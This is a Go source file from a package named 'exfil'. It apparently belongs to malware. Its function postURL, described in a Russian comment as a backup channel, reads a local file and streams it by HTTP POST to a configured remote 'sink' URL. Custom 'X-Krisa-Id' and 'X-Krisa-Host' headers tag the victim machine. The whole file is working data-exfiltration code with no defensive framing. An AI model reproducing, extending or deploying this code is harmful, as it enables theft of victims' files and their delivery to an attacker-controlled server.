package exfil

import (
	"fmt"
	"io"
	"net/http"
	"os"
)

// postURL — резервный канал: сырое тело POST на указанный URL.
func postURL(path string, c Config) error {
	f, err := os.Open(path)
	if err != nil {
		return err
	}
	defer f.Close()
	fi, err := f.Stat()
	if err != nil {
		return err
	}
	req, err := http.NewRequest(http.MethodPost, c.URL, f)
	if err != nil {
		return err
	}
	req.Header.Set("Content-Type", "application/octet-stream")
	req.Header.Set("X-Krisa-Id", c.RID)
	req.Header.Set("X-Krisa-Host", c.Host)
	req.ContentLength = fi.Size()

	client := &http.Client{Timeout: 30 * 60e9}
	resp, err := client.Do(req)
	if err != nil {
		return err
	}
	defer resp.Body.Close()
	io.Copy(io.Discard, io.LimitReader(resp.Body, 1<<20))
	if resp.StatusCode/100 != 2 {
		return fmt.Errorf("sink http %d", resp.StatusCode)
	}
	return nil
}
